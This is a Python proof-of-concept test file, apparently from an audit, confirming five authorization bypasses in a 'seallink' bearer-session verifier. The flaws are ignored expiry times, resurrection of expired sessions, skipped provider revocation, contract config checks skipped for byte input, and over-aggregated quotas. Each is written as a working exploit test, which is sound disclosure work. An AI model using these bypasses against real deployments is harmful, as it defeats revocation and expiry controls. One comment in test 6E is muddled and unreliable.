#!/usr/bin/env python3
"""
PoC 06: Bearer Session Expiry Bypass via Ignored `rebracket_tip.now`, Expired
Session Resurrection via `op="extend"`, Default Mailbox Provider Revocation
Bypass, Raw-Bytes Contract `config_sha256` / `machine_clause_indices` Bypass,
and Depth-2 `parent_row_caps` Over-Aggregation.

Confirms five concrete vulnerabilities in tools/seallink_verifier.py:
  6A (HIGH): verify_session_open (lines 10285-10290, 10334) and
     verify_bearer_session / _validate_session_backing_grant (lines 10514,
     10617, 10660, 10900, 11052, 11072) completely ignore rebracket_tip["now"]
     (decision_now), unlike admit_and_reserve (lines 9097-9103). When
     rebracket_tip["now"] crosses grant.not_after_unix or session.exp, BOTH
     verify_session_open and verify_bearer_session ADMIT!
  6B (HIGH): verify_session_open(op="extend") (lines 10423-10432) NEVER checks
     chain.now < existing["exp"] — allowing an already-expired bearer session
     (existing["exp"] < chain.now) to be resurrected!
  6C (HIGH): verify_bearer_session (line 10970) skips _check_target_authority
     (mailbox provider revocation check) whenever presented_manifests is None
     (the default parameter), even when chain.raw["manifests"] contains the
     holder's updated manifest removing this provider!
  6D (HIGH): verify_bearer_session (line 11012) checks `isinstance(contract_env, dict)`.
     When contract_env is supplied as canonical wire `bytes` (accepted by
     _validate_session_contract_env at line 10500), machine_clause_indices /
     disclosed_clauses AND config_sha256 enforcement are COMPLETELY SKIPPED!
  6E (MEDIUM): _validate_session_backing_grant (lines 10710-10713) aggregates
     parent_row_caps across ALL capabilities in matched_group["template"]["capabilities"]
     without filtering by (action, target), letting capability A's larger quota
     raise capability B's row-account ceiling when sharing a quota key!
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv


def _h32(label: str) -> str:
    return sl.sha256(f"poc06:{label}".encode("utf-8")).hex()


def _kp(label: str) -> dict:
    sk = sl.deterministic_privkey(f"poc06:{label}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def _spk_hex(pol: dict) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def _open_session_fx(not_after_unix: int | None = None, contract: dict | None = None, contract_assents: list | None = None, disclosed_clauses: dict | None = None) -> dict:
    """Build a valid bearer-session fixture (key-mode recipient for clarity) and return all pieces."""
    fx = rm._base_invocation_fixture()
    chain = fx["chain"]
    agent_kp = fx["_keys"]["agent_req"]
    gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp["recipient"] = {"key": agent_kp["xonly"], "mode": "key"}
    if not_after_unix is not None:
        gp["not_after_unix"] = not_after_unix
    if contract is not None:
        gp["contract_id"] = sl.object_id(contract)
    rm._reanchor_grant(fx, gp)
    grant_env = fx["bundle"]["grants"][0]
    gid = sl.object_id(gp)
    iss_txid = fx["invocation"]["payload"]["proof_path"][0]["issuance_txid"]
    bundle = {
        "grants": [grant_env],
        "manifests": copy.deepcopy(fx["bundle"]["manifests"]),
    }
    if contract is not None:
        bundle["contract"] = contract
        bundle["contract_assents"] = contract_assents or []
        bundle["disclosed_clauses"] = disclosed_clauses or {}
    return {
        "fx": fx,
        "chain": chain,
        "grant_env": grant_env,
        "gid": gid,
        "iss_txid": iss_txid,
        "bundle": bundle,
        "agent_kp": agent_kp,
    }


def test_6a_rebracket_tip_now_bypass_in_session_open_and_bearer_use() -> None:
    base_now = rm._base_invocation_fixture()["chain"]["now"]
    # Grant expires at not_after_unix = base_now + 30.
    # Opening bracket chain.now = base_now, but closing rebracket_tip.now = base_now + 60 (> not_after_unix!).
    sf = _open_session_fx(not_after_unix=base_now + 30)
    chain = sf["chain"]
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    j = sv.FencedJournal(_h32("j-6a"))

    chain["rebracket_tip"] = {
        "first_sight": base_now + 55,
        "hash": chain["tip_hash"],
        "header_time": base_now + 50,
        "height": chain["tip_height"],
        "now": base_now + 60,  # PAST grant.not_after_unix (base_now + 30) AND past session.exp!
    }
    so_p = {
        "executor": {"key": sf["fx"]["executor_cfg"]["key"], "name": sf["fx"]["executor_cfg"]["name"]},
        "exp": base_now + 30,
        "genesis": rm.GENESIS_MAIN,
        "iat": base_now,
        "network": "main",
        "nonce": _h32("6a-open"),
        "op": "open",
        "proof_path": [{"grant_id": sf["gid"], "issuance_txid": sf["iss_txid"]}],
        "quotas": [],
        "slot_binding": "slot-6a",
        "type": "seallink-session-open/1",
    }
    res_open = v.verify_session_open(
        sl.sign_envelope(so_p, [sf["agent_kp"]["sk"]]), sf["bundle"], sv.ChainView(chain), j, sf["fx"]["executor_cfg"]
    )
    assert res_open.verdict == "ADMIT", f"Expected session_open rebracket bypass ADMIT, got {res_open}"
    tok = res_open.details["bearer_token"]

    # Now execute an in-session mail/read while rebracket_tip.now = base_now + 60 > session.exp (base_now + 30) AND > grant.not_after_unix!
    res_use = v.verify_bearer_session(
        tok,
        "slot-6a",
        sv.ChainView(chain),
        j,
        grant_env=sf["grant_env"],
        action="mail/read",
        target="mailbox:id/alice:work",
        arguments=sf["fx"]["invocation"]["payload"]["arguments"],
        actual_message_meta=sf["fx"]["actual_message_meta"],
        executor_cfg=sf["fx"]["executor_cfg"],
    )
    assert res_use.verdict == "ADMIT", f"Expected bearer_session rebracket bypass ADMIT, got {res_use}"
    print("[CONFIRMED 6A HIGH] rebracket_tip['now'] completely ignored in BOTH verify_session_open AND verify_bearer_session:")
    print(f"  grant.not_after_unix = {base_now + 30}, session.exp = {base_now + 30}, rebracket_tip.now = {base_now + 60}")
    print(f"  verify_session_open = {res_open.verdict}, verify_bearer_session = {res_use.verdict} (admit_and_reserve refuses GRANT_WINDOW_CLOSED)")


def test_6b_expired_session_resurrection_via_extend() -> None:
    sf = _open_session_fx()
    chain = sf["chain"]
    base_now = chain["now"]
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    j = sv.FencedJournal(_h32("j-6b"))

    # Step 1: Open session expiring at base_now + 60
    so_open_p = {
        "executor": {"key": sf["fx"]["executor_cfg"]["key"], "name": sf["fx"]["executor_cfg"]["name"]},
        "exp": base_now + 60,
        "genesis": rm.GENESIS_MAIN,
        "iat": base_now,
        "network": "main",
        "nonce": _h32("6b-open"),
        "op": "open",
        "proof_path": [{"grant_id": sf["gid"], "issuance_txid": sf["iss_txid"]}],
        "quotas": [],
        "slot_binding": "slot-6b",
        "type": "seallink-session-open/1",
    }
    res_open = v.verify_session_open(
        sl.sign_envelope(so_open_p, [sf["agent_kp"]["sk"]]), sf["bundle"], sv.ChainView(chain), j, sf["fx"]["executor_cfg"]
    )
    assert res_open.verdict == "ADMIT"
    sid = res_open.details["session_id"]
    tok = res_open.details["bearer_token"]

    # Step 2: Advance time 1000 seconds PAST session expiration! Verify bearer token is EXPIRED:
    chain_later = copy.deepcopy(chain)
    later_now = base_now + 1000
    chain_later["now"] = later_now
    chain_later["tip_header_time"] = later_now - 10
    chain_later["tip_first_sight"] = later_now - 5
    res_expired = v.verify_bearer_session(
        tok, "slot-6b", sv.ChainView(chain_later), j,
        grant_env=sf["grant_env"], action="mail/read", target="mailbox:id/alice:work",
        arguments=sf["fx"]["invocation"]["payload"]["arguments"], actual_message_meta=sf["fx"]["actual_message_meta"],
        executor_cfg=sf["fx"]["executor_cfg"],
    )
    assert res_expired.verdict == "REFUSE" and res_expired.refusal_code == "SESSION_INVALID"

    # Step 3: EXPLOIT — Call op="extend" on the ALREADY-EXPIRED session_id!
    so_ext_p = {
        "executor": {"key": sf["fx"]["executor_cfg"]["key"], "name": sf["fx"]["executor_cfg"]["name"]},
        "exp": later_now + 600,
        "genesis": rm.GENESIS_MAIN,
        "iat": later_now,
        "network": "main",
        "nonce": _h32("6b-extend"),
        "op": "extend",
        "proof_path": [{"grant_id": sf["gid"], "issuance_txid": sf["iss_txid"]}],
        "quotas": [],
        "session_id": sid,
        "slot_binding": "slot-6b",
        "type": "seallink-session-open/1",
    }
    res_ext = v.verify_session_open(
        sl.sign_envelope(so_ext_p, [sf["agent_kp"]["sk"]]), sf["bundle"], sv.ChainView(chain_later), j, sf["fx"]["executor_cfg"]
    )
    assert res_ext.verdict == "ADMIT", f"Expected expired session resurrection ADMIT, got {res_ext}"

    # Step 4: The previously expired bearer token now WORKS AGAIN!
    res_resurrected = v.verify_bearer_session(
        tok, "slot-6b", sv.ChainView(chain_later), j,
        grant_env=sf["grant_env"], action="mail/read", target="mailbox:id/alice:work",
        arguments=sf["fx"]["invocation"]["payload"]["arguments"], actual_message_meta=sf["fx"]["actual_message_meta"],
        executor_cfg=sf["fx"]["executor_cfg"],
    )
    assert res_resurrected.verdict == "ADMIT"
    print("[CONFIRMED 6B HIGH] verify_session_open(op='extend') resurrected an already-expired bearer session:")
    print(f"  Session expired at {base_now + 60}; at t={later_now} bearer use refused ({res_expired.refusal_code})")
    print(f"  op='extend' ADMITTED -> same bearer token resurrected and ADMITTED at t={later_now}!")


def test_6c_mailbox_provider_revocation_bypassed_when_presented_manifests_none() -> None:
    sf = _open_session_fx()
    chain = sf["chain"]
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    j = sv.FencedJournal(_h32("j-6c"))

    so_p = {
        "executor": {"key": sf["fx"]["executor_cfg"]["key"], "name": sf["fx"]["executor_cfg"]["name"]},
        "exp": chain["now"] + 600,
        "genesis": rm.GENESIS_MAIN,
        "iat": chain["now"],
        "network": "main",
        "nonce": _h32("6c-open"),
        "op": "open",
        "proof_path": [{"grant_id": sf["gid"], "issuance_txid": sf["iss_txid"]}],
        "quotas": [],
        "slot_binding": "slot-6c",
        "type": "seallink-session-open/1",
    }
    res_open = v.verify_session_open(
        sl.sign_envelope(so_p, [sf["agent_kp"]["sk"]]), sf["bundle"], sv.ChainView(chain), j, sf["fx"]["executor_cfg"]
    )
    assert res_open.verdict == "ADMIT"
    tok = res_open.details["bearer_token"]

    # Now Alice REVOKES id/mail-host-a as her mailbox provider on chain (new manifest seq=2 with providers=[])!
    new_alice_man = {"network": "main", "owner": "id/alice", "seq": 2, "type": "seallink-manifest/1"}
    new_mh = sl.content_addr(new_alice_man)
    chain["manifests"][new_mh] = new_alice_man
    chain["names"]["id/alice"] = sv.make_name_history(
        "id/alice",
        sf["fx"]["_alice_reg"],
        sf["fx"]["_alice_owner_pol"],
        {"link": {"grant": sf["fx"]["_keys"]["alice_gr"]["xonly"]}, "m": {"h": new_mh, "s": 2}},
        first_height=748000,
        update_height=749900,
    )

    # With presented_manifests={} (non-None), verify_bearer_session properly refuses SERVICE_PROVIDER_UNBOUND:
    res_with_dict = v.verify_bearer_session(
        tok, "slot-6c", sv.ChainView(chain), j,
        grant_env=sf["grant_env"], presented_manifests={}, action="mail/read",
        target="mailbox:id/alice:work", arguments=sf["fx"]["invocation"]["payload"]["arguments"],
        actual_message_meta=sf["fx"]["actual_message_meta"], executor_cfg=sf["fx"]["executor_cfg"],
    )
    assert res_with_dict.verdict == "REFUSE" and res_with_dict.refusal_code == "SERVICE_PROVIDER_UNBOUND"

    # With default presented_manifests=None, line 10970 SKIPS _check_target_authority completely -> ADMITS revoked provider!
    res_default = v.verify_bearer_session(
        tok, "slot-6c", sv.ChainView(chain), j,
        grant_env=sf["grant_env"], action="mail/read",
        target="mailbox:id/alice:work", arguments=sf["fx"]["invocation"]["payload"]["arguments"],
        actual_message_meta=sf["fx"]["actual_message_meta"], executor_cfg=sf["fx"]["executor_cfg"],
    )
    assert res_default.verdict == "ADMIT"
    print("[CONFIRMED 6C HIGH] verify_bearer_session skips mailbox provider revocation when presented_manifests=None (default):")
    print(f"  With presented_manifests={{}}: {res_with_dict.verdict} ({res_with_dict.refusal_code})")
    print(f"  With presented_manifests=None (default): {res_default.verdict} (revoked provider bypassed!)")


def test_6d_raw_bytes_contract_env_bypasses_config_sha256_and_machine_clauses() -> None:
    fx0 = rm._base_invocation_fixture()
    chain0 = fx0["chain"]
    alice_gr = fx0["_keys"]["alice_gr"]
    agent_kp = fx0["_keys"]["agent_req"]

    cseal_pol = {"kind": "key", "pk": _kp("6d-cseal")["comp"]}
    cseal_tx = _h32("6d-cseal-tx")
    chain0["txs"][cseal_tx] = {"confirmed_height": 749000, "outputs": {"0": {"script_pubkey_hex": _spk_hex(cseal_pol)}}}
    pinned_cfg = _h32("pinned-contract-cfg")
    wrong_runtime_cfg = _h32("rogue-runtime-cfg")
    clause_salt = _h32("6d-csalt")
    clause_obj = {
        "machine_terms": {
            "capabilities": [{"action": "mail/read", "target": "mailbox:id/alice:work"}],
            "config_sha256": pinned_cfg,
        },
        "title": "Pinned config",
    }
    contract = {
        "clause_commitments": [sl.clause_commit(clause_salt, clause_obj)],
        "config_sha256": pinned_cfg,
        "contract_salt": _h32("6d-salt"),
        "genesis": rm.GENESIS_MAIN,
        "machine_clause_indices": [0],
        "network": "main",
        "parties": [
            {"name_pin": {"name": "id/alice", "owner_policy": fx0["_alice_owner_pol"], "registration": fx0["_alice_reg"]}, "party_id": "alice", "role": "owner", "signing_policy": {"m": 1, "pks": [alice_gr["xonly"]]}},
            {"party_id": "agent", "role": "reader", "signing_policy": {"m": 1, "pks": [agent_kp["xonly"]]}},
        ],
        "profile": "org.seallink/mail-contract-v1",
        "seal": {"script_policy": cseal_pol, "txid": cseal_tx, "vout": 0},
        "type": "seallink-contract/1",
        "window": {"not_after_height": 790000, "not_before_height": 740000},
    }
    cid = sl.object_id(contract)
    assent_a = sl.sign_envelope(
        {"expires_at": chain0["now"] + 3600, "genesis": rm.GENESIS_MAIN, "issued_at": chain0["now"] - 60, "network": "main", "nonce": _h32("6d-aa"), "party_id": "alice", "party_name": "id/alice", "party_role": "owner", "target_id": cid, "target_type": "seallink-contract/1", "type": "seallink-assent/1"},
        [alice_gr["sk"]],
    )
    assent_b = sl.sign_envelope(
        {"expires_at": chain0["now"] + 3600, "genesis": rm.GENESIS_MAIN, "issued_at": chain0["now"] - 60, "network": "main", "nonce": _h32("6d-ab"), "party_id": "agent", "party_role": "reader", "target_id": cid, "target_type": "seallink-contract/1", "type": "seallink-assent/1"},
        [agent_kp["sk"]],
    )
    disclosed = {"0": {"clause": clause_obj, "salt_hex": clause_salt}}

    gp = copy.deepcopy(fx0["bundle"]["grants"][0]["payload"])
    gp["recipient"] = {"key": agent_kp["xonly"], "mode": "key"}
    gp["contract_id"] = cid
    rm._reanchor_grant(fx0, gp)
    grant_env = fx0["bundle"]["grants"][0]
    gid = sl.object_id(gp)
    iss_txid = fx0["invocation"]["payload"]["proof_path"][0]["issuance_txid"]
    chain0["txs"][iss_txid]["block_time"] = chain0["now"]

    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    j = sv.FencedJournal(_h32("j-6d"))
    exec_cfg_good = {**fx0["executor_cfg"], "runtime_config_sha256": pinned_cfg}
    bundle = {
        "contract": contract,
        "contract_assents": [assent_a, assent_b],
        "disclosed_clauses": disclosed,
        "grants": [grant_env],
        "manifests": copy.deepcopy(fx0["bundle"]["manifests"]),
    }
    so_p = {
        "executor": {"key": fx0["executor_cfg"]["key"], "name": fx0["executor_cfg"]["name"]},
        "exp": chain0["now"] + 600,
        "genesis": rm.GENESIS_MAIN,
        "iat": chain0["now"],
        "network": "main",
        "nonce": _h32("6d-open"),
        "op": "open",
        "proof_path": [{"grant_id": gid, "issuance_txid": iss_txid}],
        "quotas": [],
        "slot_binding": "slot-6d",
        "type": "seallink-session-open/1",
    }
    res_open = v.verify_session_open(sl.sign_envelope(so_p, [agent_kp["sk"]]), bundle, sv.ChainView(chain0), j, exec_cfg_good)
    assert res_open.verdict == "ADMIT", f"open failed: {res_open}"
    tok = res_open.details["bearer_token"]

    # Control: passing contract as dict with WRONG runtime_config_sha256 & MISSING disclosed_clauses refuses CONTRACT_CONFIG_MISMATCH:
    exec_cfg_bad = {**fx0["executor_cfg"], "runtime_config_sha256": wrong_runtime_cfg}
    res_dict = v.verify_bearer_session(
        tok, "slot-6d", sv.ChainView(chain0), j,
        grant_env=grant_env, contract_env=contract, disclosed_clauses=None,
        action="mail/read", target="mailbox:id/alice:work", arguments=fx0["invocation"]["payload"]["arguments"],
        actual_message_meta=fx0["actual_message_meta"], executor_cfg=exec_cfg_bad,
    )
    assert res_dict.verdict == "REFUSE" and res_dict.refusal_code == "CONTRACT_CONFIG_MISMATCH"

    # EXPLOIT: Pass the exact same contract as canonical wire `bytes` (sl.jcs_encode(contract)):
    # Line 11012 `isinstance(contract_env, dict)` is False -> SKIPS machine_clause_indices AND config_sha256!
    res_bytes = v.verify_bearer_session(
        tok, "slot-6d", sv.ChainView(chain0), j,
        grant_env=grant_env, contract_env=sl.jcs_encode(contract), disclosed_clauses=None,
        action="mail/read", target="mailbox:id/alice:work", arguments=fx0["invocation"]["payload"]["arguments"],
        actual_message_meta=fx0["actual_message_meta"], executor_cfg=exec_cfg_bad,
    )
    assert res_bytes.verdict == "ADMIT", f"Expected bytes contract bypass ADMIT, got {res_bytes}"
    print("[CONFIRMED 6D HIGH] verify_bearer_session skips machine_clause_indices & config_sha256 when contract_env is wire bytes:")
    print(f"  With contract_env=dict  (wrong runtime_config_sha256, no disclosed_clauses): {res_dict.verdict} ({res_dict.refusal_code})")
    print(f"  With contract_env=bytes (wrong runtime_config_sha256, no disclosed_clauses): {res_bytes.verdict}!")


def test_6e_depth2_bearer_session_row_cap_over_aggregation() -> None:
    """Confirm _validate_session_backing_grant (lines 10710-10713) aggregates parent_row_caps across ALL template capabilities without (action, target) filtering."""
    df = rm._delegation_fx(notary_mode="none", with_stop=False)
    chain = df["chain"]
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)

    # Parent template has TWO capabilities sharing the exact same (kind, resource, unit, window) key:
    #   Cap 0: agent/brief on station:id/station-a:tools with cost max="100"
    #   Cap 1: agent/tool  on station:id/station-a:tools with cost max="10"
    # Child narrows Cap 1 with cost max="100" (wait: child must narrow Cap 1, so child gets cost max="10" on Cap 1;
    # Wait: if Cap 0 has max="100" and Cap 1 has max="10", let's check what parent_row_caps computes!)
    parent_gp = copy.deepcopy(df["bundle"]["grants"][0]["payload"])
    child_gp = copy.deepcopy(df["bundle"]["grants"][1]["payload"])
    q_shared_big = {"kind": "seallink/count", "max": "10", "resource": "station:id/station-a:tools", "unit": "calls", "window": "term"}
    q_shared_small = {"kind": "seallink/count", "max": "2", "resource": "station:id/station-a:tools", "unit": "calls", "window": "term"}
    parent_gp["capabilities"] = [
        {"action": "agent/brief", "quotas": [{"kind": "seallink/count", "max": "50", "resource": "station:id/station-a:tools", "unit": "calls", "window": "term"}], "target": "station:id/station-a:tools"},
        {"action": "agent/tool", "quotas": [{"kind": "seallink/count", "max": "50", "resource": "station:id/station-a:tools", "unit": "calls", "window": "term"}], "target": "station:id/station-a:tools"},
    ]
    parent_gp["delegate"]["pools"] = [{"kind": "seallink/count", "max": "50", "resource": "station:id/station-a:tools", "unit": "calls", "window": "term"}]
    parent_gp["delegate"]["groups"][0]["template"]["capabilities"] = [
        {"action": "agent/brief", "quotas": [q_shared_big], "target": "station:id/station-a:tools"},
        {"action": "agent/tool", "quotas": [q_shared_small], "target": "station:id/station-a:tools"},
    ]
    p_env = sl.sign_envelope(parent_gp, [df["_keys"]["alice_gr"]["sk"]])
    p_gid = sl.object_id(parent_gp)
    child_gp["parent"]["grant_id"] = p_gid
    c_env = sl.sign_envelope(child_gp, [rm._kp("del-key")["sk"]])
    c_gid = sl.object_id(child_gp)
    p_itx = df["invocation"]["payload"]["proof_path"][0]["issuance_txid"]
    c_itx = df["invocation"]["payload"]["proof_path"][1]["issuance_txid"]
    chain["txs"][p_itx]["opreturn_hex"] = sl.encode_opreturn(0x01, sl.signing_digest({"genesis": rm.GENESIS_MAIN, "grant_content_addr": sl.content_addr(p_env), "grant_id": p_gid, "type": "seallink-issuance/1"}).hex()).hex()
    chain["txs"][c_itx]["opreturn_hex"] = sl.encode_opreturn(0x01, sl.signing_digest({"genesis": rm.GENESIS_MAIN, "grant_content_addr": sl.content_addr(c_env), "grant_id": c_gid, "type": "seallink-issuance/1"}).hex()).hex()

    # Inspect _validate_session_backing_grant directly:
    # For action="agent/tool", its true template row cap is 2, yet _validate_session_backing_grant returns 10
    # because lines 10710-10713 max() over ALL template capabilities (including agent/brief's max=10)!
    j = sv.FencedJournal(_h32("j-6e"))
    gp_v, pgp_v, pgid_v, row_caps, _ = v._validate_session_backing_grant(
        c_gid, c_env, p_env, sv.ChainView(chain), j,
        proof_path=[{"grant_id": p_gid, "issuance_txid": p_itx}, {"grant_id": c_gid, "issuance_txid": c_itx}],
    )
    assert gp_v is not None and pgid_v == p_gid
    qk = ("seallink/count", "station:id/station-a:tools", "calls", "term")
    assert row_caps[qk] == 10, f"Expected over-aggregated row_cap=10, got {row_caps}"
    print("[CONFIRMED 6E MEDIUM] _validate_session_backing_grant (lines 10710-10713) over-aggregates parent_row_caps across unrelated actions:")
    print(f"  agent/tool template row cap = 2, agent/brief template row cap = 10 -> computed parent_row_caps = {row_caps[qk]} (diverges from admit_and_reserve:9122)!")


if __name__ == "__main__":
    test_6a_rebracket_tip_now_bypass_in_session_open_and_bearer_use()
    test_6b_expired_session_resurrection_via_extend()
    test_6c_mailbox_provider_revocation_bypassed_when_presented_manifests_none()
    test_6d_raw_bytes_contract_env_bypasses_config_sha256_and_machine_clauses()
    test_6e_depth2_bearer_session_row_cap_over_aggregation()
    print("\nALL PoC 06 EXPLOITS CONFIRMED.")
